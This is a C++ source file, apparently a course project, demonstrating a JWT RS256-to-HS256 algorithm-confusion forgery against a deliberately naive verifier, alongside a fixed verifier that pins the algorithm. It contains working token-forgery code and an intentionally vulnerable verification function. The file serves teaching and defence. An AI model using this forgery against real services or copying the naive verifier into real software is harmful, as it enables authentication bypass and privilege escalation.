// jwt_alg_confusion.cpp
// CIS4360 final project - Section 3 (MAC misuse)
// Demo: RS256 -> HS256 algorithm-confusion forgery against a naive JWT
// verifier, and the fix (pinning the expected algorithm server-side).
// Based on the vulnerability class described by Tim McLean, "Critical
// vulnerabilities in JSON Web Token libraries" (Auth0 blog, 2015/2020).
//
// Scenario:
//   - The server signs tokens with RSA (RS256) and publishes its RSA
//     PUBLIC key (e.g. for other services to verify tokens).
//   - A naive verifier reads the "alg" field out of the UNTRUSTED token
//     header and uses it to decide HOW to check the signature: if the
//     header says "HS256", it treats whatever key string it has on hand
//     (here, the PEM-encoded public key) as an HMAC secret.
//   - Because the "secret" HMAC key is actually a PUBLIC key, anyone who
//     has that public key (which is, by design, not secret) can forge a
//     token: sign their own header+payload with HMAC-SHA256 using the
//     public key's PEM bytes as the HMAC key, set alg to "HS256", and the
//     naive verifier will accept it.
//   - The fix: the verifier must decide the algorithm and key itself
//     (never read them from the token) and reject anything else.
//
// Build:  g++ -std=c++17 -Wall -Wextra -O2 jwt_alg_confusion.cpp -o jwt_alg_confusion -lcrypto
// Run:    ./jwt_alg_confusion sample_private.pem sample_public.pem
//
// (sample_private.pem / sample_public.pem are a throwaway 2048-bit RSA
//  keypair generated for this demo only - never use test keys like these
//  for anything real.)

#include <openssl/evp.h>
#include <openssl/hmac.h>
#include <openssl/pem.h>
#include <openssl/err.h>

#include <cstdio>
#include <cstring>
#include <fstream>
#include <iostream>
#include <sstream>
#include <stdexcept>
#include <string>
#include <vector>

using Bytes = std::vector<uint8_t>;

// ---------- base64url (no padding), as used by JWT -------------------------

static const char B64URL[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";

static std::string base64url_encode(const Bytes& in) {
    std::string out;
    size_t i = 0;
    for (; i + 3 <= in.size(); i += 3) {
        uint32_t n = (in[i] << 16) | (in[i+1] << 8) | in[i+2];
        out += B64URL[(n >> 18) & 0x3F];
        out += B64URL[(n >> 12) & 0x3F];
        out += B64URL[(n >> 6) & 0x3F];
        out += B64URL[n & 0x3F];
    }
    size_t rem = in.size() - i;
    if (rem == 1) {
        uint32_t n = in[i] << 16;
        out += B64URL[(n >> 18) & 0x3F];
        out += B64URL[(n >> 12) & 0x3F];
    } else if (rem == 2) {
        uint32_t n = (in[i] << 16) | (in[i+1] << 8);
        out += B64URL[(n >> 18) & 0x3F];
        out += B64URL[(n >> 12) & 0x3F];
        out += B64URL[(n >> 6) & 0x3F];
    }
    return out; // unpadded, per JWT convention
}
static std::string base64url_encode(const std::string& s) {
    return base64url_encode(Bytes(s.begin(), s.end()));
}

static int b64val(char c) {
    if (c >= 'A' && c <= 'Z') return c - 'A';
    if (c >= 'a' && c <= 'z') return c - 'a' + 26;
    if (c >= '0' && c <= '9') return c - '0' + 52;
    if (c == '-') return 62;
    if (c == '_') return 63;
    return -1;
}
static Bytes base64url_decode(const std::string& in) {
    Bytes out;
    int val = 0, bits = -8;
    for (char c : in) {
        int v = b64val(c);
        if (v < 0) continue;
        val = (val << 6) | v;
        bits += 6;
        if (bits >= 0) {
            out.push_back((uint8_t)((val >> bits) & 0xFF));
            bits -= 8;
        }
    }
    return out;
}

static std::string read_file(const std::string& path) {
    std::ifstream f(path, std::ios::binary);
    if (!f) throw std::runtime_error("cannot open " + path);
    std::ostringstream ss;
    ss << f.rdbuf();
    return ss.str();
}

// ---------- RSA (RS256) signing and verification, via OpenSSL EVP ----------

static Bytes rsa_sha256_sign(const std::string& privateKeyPem, const std::string& signingInput) {
    BIO* bio = BIO_new_mem_buf(privateKeyPem.data(), (int)privateKeyPem.size());
    EVP_PKEY* pkey = PEM_read_bio_PrivateKey(bio, nullptr, nullptr, nullptr);
    BIO_free(bio);
    if (!pkey) throw std::runtime_error("failed to load RSA private key");

    EVP_MD_CTX* ctx = EVP_MD_CTX_new();
    size_t sigLen = 0;
    Bytes sig;
    bool ok = EVP_DigestSignInit(ctx, nullptr, EVP_sha256(), nullptr, pkey) == 1 &&
              EVP_DigestSign(ctx, nullptr, &sigLen, (const unsigned char*)signingInput.data(), signingInput.size()) == 1;
    if (ok) {
        sig.resize(sigLen);
        ok = EVP_DigestSign(ctx, sig.data(), &sigLen, (const unsigned char*)signingInput.data(), signingInput.size()) == 1;
        sig.resize(sigLen);
    }
    EVP_MD_CTX_free(ctx);
    EVP_PKEY_free(pkey);
    if (!ok) throw std::runtime_error("RSA signing failed");
    return sig;
}

static bool rsa_sha256_verify(const std::string& publicKeyPem, const std::string& signingInput, const Bytes& sig) {
    BIO* bio = BIO_new_mem_buf(publicKeyPem.data(), (int)publicKeyPem.size());
    EVP_PKEY* pkey = PEM_read_bio_PUBKEY(bio, nullptr, nullptr, nullptr);
    BIO_free(bio);
    if (!pkey) throw std::runtime_error("failed to load RSA public key");

    EVP_MD_CTX* ctx = EVP_MD_CTX_new();
    int rc = 0;
    if (EVP_DigestVerifyInit(ctx, nullptr, EVP_sha256(), nullptr, pkey) == 1)
        rc = EVP_DigestVerify(ctx, sig.data(), sig.size(), (const unsigned char*)signingInput.data(), signingInput.size());
    EVP_MD_CTX_free(ctx);
    EVP_PKEY_free(pkey);
    return rc == 1;
}

// ---------- HMAC-SHA256 (HS256) ---------------------------------------------

static Bytes hmac_sha256(const std::string& key, const std::string& signingInput) {
    unsigned char out[EVP_MAX_MD_SIZE];
    unsigned int outLen = 0;
    HMAC(EVP_sha256(), key.data(), (int)key.size(),
         (const unsigned char*)signingInput.data(), signingInput.size(), out, &outLen);
    return Bytes(out, out + outLen);
}

// ---------- a tiny, deliberately naive JWT "library" ------------------------
//
// verify_NAIVE() reproduces the exact bug McLean describes: it trusts the
// "alg" field taken from the UNTRUSTED token to decide which verification
// routine to run, and for HS256 it uses whatever "key material" it has on
// hand (here, the server's own RSA public key PEM) as the HMAC secret.

struct Jwt {
    std::string header_b64, payload_b64, sig_b64;
    std::string header_json, payload_json;
    Bytes signature;
};

static Jwt parse_jwt(const std::string& token) {
    size_t p1 = token.find('.');
    size_t p2 = token.find('.', p1 + 1);
    if (p1 == std::string::npos || p2 == std::string::npos)
        throw std::runtime_error("malformed token");
    Jwt j;
    j.header_b64 = token.substr(0, p1);
    j.payload_b64 = token.substr(p1 + 1, p2 - p1 - 1);
    j.sig_b64 = token.substr(p2 + 1);
    Bytes h = base64url_decode(j.header_b64), p = base64url_decode(j.payload_b64);
    j.header_json = std::string(h.begin(), h.end());
    j.payload_json = std::string(p.begin(), p.end());
    j.signature = base64url_decode(j.sig_b64);
    return j;
}

// Extremely small helper: pull out "alg":"XXX" from a JSON header string.
// (A real library uses a JSON parser; this is just enough for the demo.)
static std::string extract_alg(const std::string& headerJson) {
    size_t p = headerJson.find("\"alg\"");
    if (p == std::string::npos) return "";
    p = headerJson.find(':', p);
    p = headerJson.find('"', p + 1);
    size_t q = headerJson.find('"', p + 1);
    return headerJson.substr(p + 1, q - p - 1);
}

// THE BUG: algorithm comes from the token itself.
static bool verify_NAIVE(const std::string& token, const std::string& keyMaterialPem) {
    Jwt j = parse_jwt(token);
    std::string alg = extract_alg(j.header_json);
    std::string signingInput = j.header_b64 + "." + j.payload_b64;

    if (alg == "RS256") {
        return rsa_sha256_verify(keyMaterialPem, signingInput, j.signature);
    } else if (alg == "HS256") {
        // BUG: treats the RSA PUBLIC key PEM text as an HMAC secret, because
        // the token itself said "use HMAC" and this is the only key the
        // verifier has configured.
        Bytes expected = hmac_sha256(keyMaterialPem, signingInput);
        return expected.size() == j.signature.size() &&
               CRYPTO_memcmp(expected.data(), j.signature.data(), expected.size()) == 0;
    }
    return false; // alg: "none" and anything else rejected
}

// THE FIX: the verifier is told, out of band, which single algorithm and
// key it must use for THIS token's purpose. It does not consult the
// token's own "alg" field at all for that decision; it only confirms the
// header matches what was expected, as a sanity check.
static bool verify_FIXED_expectRS256(const std::string& token, const std::string& rsaPublicKeyPem) {
    Jwt j = parse_jwt(token);
    std::string alg = extract_alg(j.header_json);
    if (alg != "RS256") return false; // refuse anything else outright
    std::string signingInput = j.header_b64 + "." + j.payload_b64;
    return rsa_sha256_verify(rsaPublicKeyPem, signingInput, j.signature);
}

// ---------- building tokens --------------------------------------------------

static std::string make_token_RS256(const std::string& payloadJson, const std::string& privateKeyPem) {
    std::string header = "{\"alg\":\"RS256\",\"typ\":\"JWT\"}";
    std::string h64 = base64url_encode(header), p64 = base64url_encode(payloadJson);
    std::string signingInput = h64 + "." + p64;
    Bytes sig = rsa_sha256_sign(privateKeyPem, signingInput);
    return signingInput + "." + base64url_encode(sig);
}

// The attacker forges an HS256 token, HMAC-signing it with the server's own
// RSA PUBLIC key text as the "secret" -- which is public knowledge.
static std::string forge_token_HS256(const std::string& payloadJson, const std::string& rsaPublicKeyPem) {
    std::string header = "{\"alg\":\"HS256\",\"typ\":\"JWT\"}";
    std::string h64 = base64url_encode(header), p64 = base64url_encode(payloadJson);
    std::string signingInput = h64 + "." + p64;
    Bytes sig = hmac_sha256(rsaPublicKeyPem, signingInput);
    return signingInput + "." + base64url_encode(sig);
}

int main(int argc, char** argv) {
    try {
        std::string privPath = (argc > 1) ? argv[1] : "sample_private.pem";
        std::string pubPath  = (argc > 2) ? argv[2] : "sample_public.pem";
        std::string privPem = read_file(privPath);
        std::string pubPem  = read_file(pubPath);

        std::cout << "=== JWT algorithm-confusion forgery (RS256 -> HS256) ===\n";
        std::cout << "(mirrors the vulnerability class described by Tim McLean, Auth0 blog, 2015/2020)\n\n";

        // 1. The server issues a legitimate, low-privilege token.
        std::string legitPayload = "{\"loggedInAs\":\"alice\",\"admin\":false}";
        std::string legitToken = make_token_RS256(legitPayload, privPem);
        std::cout << "[Server] issues a legitimate RS256 token for alice (not an admin):\n  "
                  << legitToken.substr(0, 60) << "...\n\n";

        // 2. The RSA PUBLIC key is, by design, public -- the attacker has it
        //    (e.g. from a /.well-known/jwks.json endpoint, or simply the
        //    server's published verification key).
        std::cout << "[Attacker] obtains the server's RSA PUBLIC key (this is meant to be public):\n";
        std::cout << pubPem.substr(0, pubPem.find('\n', 30)) << "...\n\n";

        // 3. The attacker forges an admin token, HMAC-signing it with the
        //    PEM TEXT of that public key as the "secret", and sets alg to HS256.
        std::string forgedPayload = "{\"loggedInAs\":\"attacker\",\"admin\":true}";
        std::string forgedToken = forge_token_HS256(forgedPayload, pubPem);
        std::cout << "[Attacker] forges an admin token using alg=HS256 and the PUBLIC key as the HMAC secret:\n  "
                  << forgedToken.substr(0, 60) << "...\n\n";

        // 4. The naive verifier (which only has the RSA public key
        //    configured, and lets the token's own header pick the algorithm)
        //    is tricked.
        bool naiveAccepted = verify_NAIVE(forgedToken, pubPem);
        std::cout << "[Server/NAIVE verifier] checking forged token (lets token pick alg):\n";
        std::cout << "  result: " << (naiveAccepted ? "ACCEPTED  <-- forgery succeeded! attacker is now \"admin\":true"
                                                      : "rejected") << "\n\n";

        // Sanity check: the legitimate token still verifies normally.
        bool legitStillOk = verify_NAIVE(legitToken, pubPem);
        std::cout << "  (sanity check: legitimate RS256 token still verifies: "
                  << (legitStillOk ? "yes" : "no") << ")\n\n";

        // 5. The fix: pin the expected algorithm server-side and never take
        //    it from the token.
        std::cout << "=== Same forged token against the FIXED verifier (algorithm pinned to RS256) ===\n\n";
        bool fixedAccepted = verify_FIXED_expectRS256(forgedToken, pubPem);
        std::cout << "[Server/FIXED verifier] checking forged token (expects RS256 only):\n";
        std::cout << "  result: " << (fixedAccepted ? "ACCEPTED (unexpected!)" : "rejected  <-- forgery fails") << "\n";
        std::cout << "  Why: the server decided out-of-band that this endpoint only accepts\n"
                  << "       RS256 tokens verified with its own RSA public key; the attacker's\n"
                  << "       HS256 token is refused before any signature math even runs.\n\n";

        bool fixedLegitOk = verify_FIXED_expectRS256(legitToken, pubPem);
        std::cout << "  (sanity check: legitimate RS256 token still verifies under the fix: "
                  << (fixedLegitOk ? "yes" : "no") << ")\n";

        return (naiveAccepted && legitStillOk && !fixedAccepted && fixedLegitOk) ? 0 : 2;
    } catch (const std::exception& e) {
        std::cerr << "Error: " << e.what() << "\n";
        std::cerr << "Usage: " << argv[0] << " <private_key.pem> <public_key.pem>\n";
        return 1;
    }
}
